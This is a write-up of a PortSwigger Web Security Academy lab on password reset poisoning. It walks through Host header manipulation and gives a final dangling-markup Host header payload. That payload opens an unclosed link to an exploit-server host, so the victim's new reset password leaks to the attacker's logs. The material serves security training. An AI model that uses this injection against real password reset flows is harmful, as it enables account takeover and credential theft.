---
title: "Password Reset Poisoning via Dangling Markup | PortSwigger"
description: >-
  Password Reset Poisoning via Dangling Markup notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: globe
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Password Reset Poisoning via Dangling Markup

### Password Reset Poisoning via Dangling Markup

{% embed URL="https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-password-reset-poisoning-via-dangling-markup" %}

**Description of lab**

This lab is vulnerable to a **password reset poisoning via dangling markup**. /
By using the wrong HTML management in the reset email, it is possible to divert the link sent to a user and retrieve his new password.

**Objective:** log in to **carlos account**.

**Credentials provided:**

* User: `wiener`
* Password: `peter`

<figure><img src="../../.gitbook/assets/{53BF6076-1161-46BC-92F4-BEDB5A2B8F23}.png" alt=""><figcaption></figcaption></figure>

All emails can be viewed via the email client of the operating server**.

<figure><img src="../../.gitbook/assets/{83863EFF-544D-4553-9304-A5BE4598E57E}.png" alt=""><figcaption></figcaption></figure>

**Observation initiale**

A password reset feature is available. /
After the request, an HTML email is sent with the following content:

{% code overflow="wrap" %}
```http
<p>Hello!</p><p>Please <a href='https://0a2e00ee040867fe812cd4f900e700cb.web-security-academy.net/login'>click here</a> to login with your new password: AGSoZyzfot</p><p>Thanks,<br/>Support team</p><i>This email has been scanned by the MacCarthy Email Security service</i>
```
{% endcode %}

The connection link is built dynamically from the **Host** header of the query.

**Behavioral analysis**

If you change the Host header to include an arbitrary port:

```http
Host: 0a2e00ee040867fe812cd4f900e700cb.web-security-academy.net:1234
```

The port is correctly reflected in the email received. /
This confirms that the value of **Host** is embedded without strict validation in the HTML of the email.

<figure><img src="../../.gitbook/assets/{44D69839-06A8-496E-864D-14534E60BC53}.png" alt=""><figcaption></figcaption></figure>

**Exploitation via dangling markup**

A Host value containing an apostrophe is then injected, thus breaking the HTML attribute:

```http
Host: 0a2e00ee040867fe812cd4f900e700cb.web-security-academy.net:1234'HELLOO
```

The content is interpreted by the email client, which indicates a usable HTML injection.

<figure><img src="../../.gitbook/assets/{E94355E7-569F-4AFA-815B-811CBB438CA3}.png" alt=""><figcaption></figcaption></figure>

**Payload final**

This behavior is exploited by opening a `<a href>` tag without closing it properly, so that the rest of the email content (including the password) is interpreted as part of the URL:

```http
Host: 0a2e00ee040867fe812cd4f900e700cb.web-security-academy.net:1234' <a href="https://exploit-0aae00f3041e67018152d3fe010000c3.exploit-server.net/?
```

<figure><img src="../../.gitbook/assets/{B8A53E26-D351-439C-828E-0CE50E6139EB}.png" alt=""><figcaption></figcaption></figure>

**Result**

When email is generated and sent to **carlos**, the email client interprets the injected HTML. /
The new password is then included in the URL and transmitted automatically to the operating **server**.

Carlos' password is retrieved from the server logs, which allows you to log in to his account and validate the lab.

<figure><img src="../../.gitbook/assets/{C488527E-7DDB-42FE-992B-31362FBF8064}.png" alt=""><figcaption></figcaption></figure>
